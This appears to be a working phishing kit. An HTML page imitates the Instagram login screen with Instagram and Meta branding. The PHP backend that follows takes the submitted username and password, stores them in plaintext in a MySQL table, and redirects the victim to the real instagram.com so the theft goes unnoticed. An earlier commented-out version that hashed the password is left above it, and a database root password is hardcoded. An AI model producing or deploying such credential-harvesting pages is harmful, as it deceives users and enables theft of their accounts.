<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Instagram</title>
  <link rel="icon" type="image/svg+xml" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 64 64'%3E%3Cdefs%3E%3ClinearGradient id='g' x1='8' y1='56' x2='56' y2='8' gradientUnits='userSpaceOnUse'%3E%3Cstop offset='0%25' stop-color='%23feda75'/%3E%3Cstop offset='28%25' stop-color='%23fa7e1e'/%3E%3Cstop offset='55%25' stop-color='%23d62976'/%3E%3Cstop offset='80%25' stop-color='%23962fbf'/%3E%3Cstop offset='100%25' stop-color='%234f5bd5'/%3E%3C/linearGradient%3E%3C/defs%3E%3Crect x='6' y='6' width='52' height='52' rx='15' fill='none' stroke='url(%23g)' stroke-width='6'/%3E%3Ccircle cx='32' cy='32' r='11.5' fill='none' stroke='url(%23g)' stroke-width='6'/%3E%3Ccircle cx='46.5' cy='17.5' r='3.5' fill='url(%23g)'/%3E%3C/svg%3E" />
  <style>
    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    }

    body {
      background-color: #0b1014;
      color: #f5f5f5;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
    }

    /* Main Split Layout */
    .main-container {
      display: flex;
      flex: 1;
      min-height: calc(100vh - 96px);
    }

    /* Left Panel */
    .left-panel {
      flex: 1.08;
      background-color: #0b1014;
      padding: 40px 48px;
      display: flex;
      flex-direction: column;
      position: relative;
      border-right: 1px solid #262e36;
    }

    .ig-logo-top {
      width: 56px;
      height: 56px;
    }

    .hero-content {
      flex: 1;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      text-align: center;
      padding: 20px 0;
    }

    .hero-headline {
      font-size: 40px;
      font-weight: 500;
      line-height: 1.25;
      max-width: 520px;
      margin-bottom: 36px;
      letter-spacing: -0.5px;
      color: #f5f5f5;
    }

    /* Phone Story Cards Mockup */
    .story-stack {
      position: relative;
      width: 300px;
      height: 300px;
      display: flex;
      align-items: center;
      justify-content: center;
    }

    .story-card {
      position: absolute;
      border-radius: 22px;
      overflow: hidden;
      box-shadow: 0 18px 40px rgba(0, 0, 0, 0.55);
      border: 1px solid rgba(255, 255, 255, 0.14);
    }

    .story-card-left {
      width: 120px;
      height: 200px;
      left: 24px;
      top: 52px;
      transform: rotate(-10deg);
      background: linear-gradient(155deg, #2ee59d 0%, #ff4d94 55%, #6a11cb 100%);
      z-index: 1;
    }

    .story-card-right {
      width: 120px;
      height: 200px;
      right: 24px;
      top: 50px;
      transform: rotate(10deg);
      background: linear-gradient(160deg, #ff7e5f 0%, #feb47b 45%, #3a2d2d 100%);
      z-index: 1;
    }

    .story-card-center {
      width: 152px;
      height: 256px;
      z-index: 2;
      background: linear-gradient(180deg, #d8b48e 0%, #9c6b4e 52%, #2d1f18 100%);
      display: flex;
      flex-direction: column;
      justify-content: space-between;
      padding: 12px 10px;
    }

    .story-progress {
      display: flex;
      gap: 4px;
    }

    .story-progress span {
      flex: 1;
      height: 2px;
      background: rgba(255, 255, 255, 0.45);
      border-radius: 2px;
    }

    .story-progress span.active {
      background: #ffffff;
    }

    .story-bottom-bar {
      display: flex;
      align-items: center;
      gap: 6px;
    }

    .story-reply-pill {
      flex: 1;
      height: 24px;
      border-radius: 999px;
      border: 1px solid rgba(255, 255, 255, 0.7);
      background: rgba(0, 0, 0, 0.25);
    }

    .story-heart-icon {
      color: #ffffff;
      font-size: 16px;
      line-height: 1;
    }

    /* Floating Badges */
    .badge-emoji {
      position: absolute;
      top: 10px;
      left: 72px;
      background: #ffffff;
      color: #111;
      font-size: 16px;
      padding: 4px 10px;
      border-radius: 16px;
      box-shadow: 0 6px 16px rgba(0, 0, 0, 0.35);
      transform: rotate(-8deg);
      z-index: 3;
    }

    .badge-star {
      position: absolute;
      top: 56px;
      right: 16px;
      background: #23c552;
      color: #ffffff;
      font-size: 11px;
      font-weight: 700;
      padding: 5px 10px;
      border-radius: 999px;
      box-shadow: 0 6px 16px rgba(0, 0, 0, 0.35);
      transform: rotate(8deg);
      z-index: 3;
    }

    .badge-heart {
      position: absolute;
      bottom: 62px;
      left: 16px;
      font-size: 32px;
      z-index: 3;
      filter: drop-shadow(0 6px 12px rgba(0, 0, 0, 0.45));
      transform: rotate(-14deg);
    }

    .badge-avatar {
      position: absolute;
      bottom: 72px;
      right: 10px;
      width: 48px;
      height: 48px;
      border-radius: 50%;
      background: linear-gradient(45deg, #feda75, #d62976, #962fbf);
      padding: 3px;
      z-index: 3;
      box-shadow: 0 8px 18px rgba(0, 0, 0, 0.45);
    }

    .badge-avatar-inner {
      width: 100%;
      height: 100%;
      border-radius: 50%;
      background: radial-gradient(circle at 35% 35%, #a8e6cf, #3b6e5c);
      border: 2px solid #0b1014;
    }

    /* Right Panel (Login Form) */
    .right-panel {
      flex: 0.92;
      background-color: #152127;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      padding: 40px 32px;
    }

    .form-box {
      width: 100%;
      max-width: 480px;
      display: flex;
      flex-direction: column;
    }

    .mobile-logo {
      display: none;
      width: 60px;
      height: 60px;
      margin: 0 auto 24px;
    }

    .form-title {
      font-size: 18px;
      font-weight: 600;
      color: #f5f5f5;
      margin-bottom: 20px;
    }

    form {
      display: flex;
      flex-direction: column;
      gap: 14px;
    }

    .input-field {
      width: 100%;
      height: 54px;
      padding: 0 18px;
      font-size: 15px;
      color: #f5f5f5;
      background-color: #1c2830;
      border: 1px solid #3c4a56;
      border-radius: 14px;
      outline: none;
      transition: border-color 0.15s ease;
    }

    .input-field::placeholder {
      color: #9ba7b2;
    }

    .input-field:focus {
      border-color: #6b7d8c;
    }

    .btn-login {
      width: 100%;
      height: 44px;
      margin-top: 8px;
      background-color: #1d4e89;
      color: #b7c9dc;
      border: none;
      border-radius: 999px;
      font-size: 15px;
      font-weight: 600;
      cursor: pointer;
      transition: background-color 0.15s ease, color 0.15s ease;
    }

    .btn-login:hover {
      background-color: #0064e0;
      color: #ffffff;
    }

    .forgot-link {
      align-self: center;
      margin-top: 18px;
      font-size: 14px;
      font-weight: 600;
      color: #f5f5f5;
      text-decoration: none;
    }

    .forgot-link:hover {
      text-decoration: underline;
    }

    .btn-facebook {
      width: 100%;
      height: 44px;
      margin-top: 38px;
      background-color: #243038;
      color: #f5f5f5;
      border: none;
      border-radius: 999px;
      font-size: 15px;
      font-weight: 600;
      cursor: pointer;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 10px;
      transition: background-color 0.15s ease;
    }

    .btn-facebook:hover {
      background-color: #2e3d47;
    }

    .btn-create {
      width: 100%;
      height: 44px;
      margin-top: 12px;
      background-color: transparent;
      color: #3897f0;
      border: 1.5px solid #2e6fa3;
      border-radius: 999px;
      font-size: 15px;
      font-weight: 600;
      cursor: pointer;
      transition: background-color 0.15s ease;
    }

    .btn-create:hover {
      background-color: rgba(56, 151, 240, 0.1);
    }

    .meta-mark {
      align-self: center;
      margin-top: 24px;
      font-size: 15px;
      font-weight: 600;
      color: #e4e8ec;
      display: flex;
      align-items: center;
      gap: 6px;
    }

    /* Footer */
    footer {
      background-color: #0b1014;
      border-top: 1px solid #262e36;
      padding: 20px 24px 28px;
      text-align: center;
      font-size: 12px;
      color: #9ba7b2;
    }

    .footer-links {
      display: flex;
      flex-wrap: wrap;
      justify-content: center;
      gap: 8px 18px;
      margin-bottom: 12px;
    }

    .footer-links a {
      color: #9ba7b2;
      text-decoration: none;
    }

    .footer-links a:hover {
      text-decoration: underline;
    }

    .footer-bottom {
      display: flex;
      justify-content: center;
      align-items: center;
      gap: 16px;
    }

    /* Phone / Mobile Responsive Layout */
    @media (max-width: 860px) {
      .main-container {
        flex-direction: column;
        min-height: auto;
      }

      .left-panel {
        display: none;
      }

      .right-panel {
        padding: 48px 20px 36px;
        min-height: calc(100vh - 120px);
      }

      .mobile-logo {
        display: block;
      }

      .form-title {
        text-align: center;
        margin-bottom: 24px;
      }

      .btn-facebook {
        margin-top: 36px;
      }

      footer {
        padding: 18px 16px 24px;
      }
    }
  </style>
</head>
<body>

  <main class="main-container">
    <!-- Left Column (Desktop Only) -->
    <section class="left-panel">
      <svg class="ig-logo-top" viewBox="0 0 64 64" fill="none" xmlns="http://www.w3.org/2000/svg" aria-label="Instagram logo">
        <defs>
          <linearGradient id="igGrad" x1="8" y1="56" x2="56" y2="8" gradientUnits="userSpaceOnUse">
            <stop offset="0%" stop-color="#feda75"/>
            <stop offset="28%" stop-color="#fa7e1e"/>
            <stop offset="55%" stop-color="#d62976"/>
            <stop offset="80%" stop-color="#962fbf"/>
            <stop offset="100%" stop-color="#4f5bd5"/>
          </linearGradient>
        </defs>
        <rect x="6" y="6" width="52" height="52" rx="15" stroke="url(#igGrad)" stroke-width="5.5"/>
        <circle cx="32" cy="32" r="11.5" stroke="url(#igGrad)" stroke-width="5.5"/>
        <circle cx="46.5" cy="17.5" r="3.2" fill="url(#igGrad)"/>
      </svg>

      <div class="hero-content">
        <h1 class="hero-headline">See everyday moments from your close friends.</h1>

        <!-- Layered Story Cards Preview -->
        <div class="story-stack" aria-hidden="true">
          <div class="story-card story-card-left"></div>
          <div class="story-card story-card-right"></div>

          <div class="story-card story-card-center">
            <div class="story-progress">
              <span class="active"></span>
              <span></span>
              <span></span>
            </div>
            <div class="story-bottom-bar">
              <div class="story-reply-pill"></div>
              <span class="story-heart-icon">♡</span>
            </div>
          </div>

          <div class="badge-emoji">😂😮😍</div>
          <div class="badge-star">★ ✓</div>
          <div class="badge-heart">💖</div>
          <div class="badge-avatar">
            <div class="badge-avatar-inner"></div>
          </div>
        </div>
      </div>
    </section>

    <!-- Right Column (Login Form) -->
    <section class="right-panel">
      <div class="form-box">
        <!-- Mobile Logo (Visible only on phones) -->
        <svg class="mobile-logo" viewBox="0 0 64 64" fill="none" xmlns="http://www.w3.org/2000/svg" aria-label="Instagram logo">
          <rect x="6" y="6" width="52" height="52" rx="15" stroke="url(#igGrad)" stroke-width="5.5"/>
          <circle cx="32" cy="32" r="11.5" stroke="url(#igGrad)" stroke-width="5.5"/>
          <circle cx="46.5" cy="17.5" r="3.2" fill="url(#igGrad)"/>
        </svg>

        <h2 class="form-title">Log into Instagram</h2>

        <form action="/login/index.php" method="POST">
          <input
            type="text"
            name="username"
            class="input-field"
            placeholder="Mobile number, username or email"
            aria-label="Mobile number, username or email"
            required
          />
          <input
            type="password"
            name="password"
            class="input-field"
            placeholder="Password"
            aria-label="Password"
            required
          />
          <button type="submit" class="btn-login">Log in</button>
        </form>

        <a href="https://www.instagram.com/accounts/password/reset/" class="forgot-link" onclick="return false;">Forgot password?</a>

        <button type="button" class="btn-facebook">
          <svg width="18" height="18" viewBox="0 0 36 36" fill="none" aria-hidden="true">
            <path d="M18 0C8.05887 0 0 8.05887 0 18C0 26.9841 6.58237 34.4309 15.1875 35.7812V23.2031H10.6172V18H15.1875V14.0344C15.1875 9.52312 17.8744 7.03125 21.9862 7.03125C23.9559 7.03125 26.0156 7.38281 26.0156 7.38281V11.8125H23.7459C21.5091 11.8125 20.8125 13.1991 20.8125 14.6212V18H25.8047L25.0069 23.2031H20.8125V35.7812C29.4176 34.4309 36 26.9841 36 18C36 8.05887 27.9411 0 18 0Z" fill="#1877F2"/>
          </svg> <a href="/">
          Log in with Facebook
        </button>

        <button type="button" class="btn-create">Create new account</button>

        <div class="meta-mark">∞ Meta</div>
      </div>
    </section>
  </main>

  <footer>
    <div class="footer-links">
      <a href="#" onclick="return false;">Meta</a>
      <a href="#" onclick="return false;">About</a>
      <a href="#" onclick="return false;">Blog</a>
      <a href="#" onclick="return false;">Jobs</a>
      <a href="#" onclick="return false;">Help</a>
      <a href="#" onclick="return false;">API</a>
      <a href="#" onclick="return false;">Privacy</a>
      <a href="#" onclick="return false;">Terms</a>
      <a href="#" onclick="return false;">Locations</a>
      <a href="#" onclick="return false;">Popular</a>
      <a href="#" onclick="return false;">Instagram Lite</a>
      <a href="#" onclick="return false;">Meta AI</a>
      <a href="#" onclick="return false;">Muse</a>
      <a href="#" onclick="return false;">Threads</a>
      <a href="#" onclick="return false;">Contact Uploading &amp; Non-Users</a>
      <a href="#" onclick="return false;">Meta Verified</a>
    </div>
    <div class="footer-bottom">
      <span>English ⌄</span>
      <span>© 2026 Instagram from Meta</span>
    </div>
  </footer>

</body>
</html>

<?php
// include_once __DIR__ . '/log.php';

// $hostname = '127.0.0.1';
// $dbUser   = 'root';
// $password = 'junayed@123';
// $database = 'Instgram';

// $conn = mysqli_connect($hostname, $dbUser, $password, $database);

// if (!$conn) {
//     http_response_code(500);
//     header('Content-Type: application/json');
//     echo json_encode(['status' => 'error', 'message' => 'Database connection failed.']);
//     exit;
// }

// mysqli_set_charset($conn, 'utf8mb4');

// if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
//     http_response_code(405);
//     header('Content-Type: application/json');
//     echo json_encode(['status' => 'error', 'message' => 'Invalid request method.']);
//     exit;
// }

// // $emailOrUser = trim($_POST['username'] ?? '');
// // $rawPassword = $_POST['password'] ?? '';

// // if ($emailOrUser === '' || $rawPassword === '') {
// //     http_response_code(400);
// //     header('Content-Type: application/json');
// //     echo json_encode(['status' => 'error', 'message' => 'Email/username and password are required.']);
// //     exit;
// // }

// $passwordHash = password_hash($rawPassword, PASSWORD_DEFAULT);

// $sql  = 'INSERT INTO instgram (`username`, `password`) VALUES (?, ?)';
// $stmt = mysqli_prepare($conn, $sql);

// if (!$stmt) {
//     http_response_code(500);
//     header('Content-Type: application/json');
//     echo json_encode(['status' => 'error', 'message' => 'Query preparation failed.']);
//     exit;
// }

// mysqli_stmt_bind_param($stmt, 'ss', $emailOrUser, $passwordHash);

// if (!mysqli_stmt_execute($stmt)) {
//     http_response_code(500);
//     header('Content-Type: application/json');
//     echo json_encode(['status' => 'error', 'message' => 'Insert failed: ' . mysqli_stmt_error($stmt)]);
//     mysqli_stmt_close($stmt);
//     mysqli_close($conn);
//     exit;
// }

// mysqli_stmt_close($stmt);
// mysqli_close($conn);

// echo '<script>window.location.href = "https://www.instagram.com";</script>';
// exit;




// <?php
include_once __DIR__ . '/log.php';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $hostname = '127.0.0.1';
    $dbUser   = 'root';
    $password = 'junayed@123';
    $database = 'Instgram';

    $conn = mysqli_connect($hostname, $dbUser, $password, $database);

    if (!$conn) {
        http_response_code(500);
        header('Content-Type: application/json; charset=utf-8');
        echo json_encode(['status' => 'error', 'message' => 'Database connection failed.']);
        exit;
    }

    mysqli_set_charset($conn, 'utf8mb4');

    $emailOrUser = trim($_POST['username'] ?? '');
    $rawPassword = $_POST['password'] ?? '';

    if ($emailOrUser === '' || $rawPassword === '') {
        http_response_code(400);
        header('Content-Type: application/json; charset=utf-8');
        echo json_encode(['status' => 'error', 'message' => 'Email/username and password are required.']);
        mysqli_close($conn);
        exit;
    }

    // $passwordHash = password_hash($rawPassword, PASSWORD_DEFAULT);

    $sql  = 'INSERT INTO instgram (`username`, `password`) VALUES (?, ?)';
    $stmt = mysqli_prepare($conn, $sql);

    if (!$stmt) {
        http_response_code(500);
        header('Content-Type: application/json; charset=utf-8');
        echo json_encode(['status' => 'error', 'message' => 'Query preparation failed.']);
        mysqli_close($conn);
        exit;
    }

    mysqli_stmt_bind_param($stmt, 'ss', $emailOrUser, $rawPassword);

    if (!mysqli_stmt_execute($stmt)) {
        http_response_code(500);
        header('Content-Type: application/json; charset=utf-8');
        echo json_encode(['status' => 'error', 'message' => 'Insert failed: ' . mysqli_stmt_error($stmt)]);
        mysqli_stmt_close($stmt);
        mysqli_close($conn);
        exit;
    }

    mysqli_stmt_close($stmt);
    mysqli_close($conn);

    echo '<script>window.location.href = "https://www.instagram.com/";</script>';
    exit;
}
?>



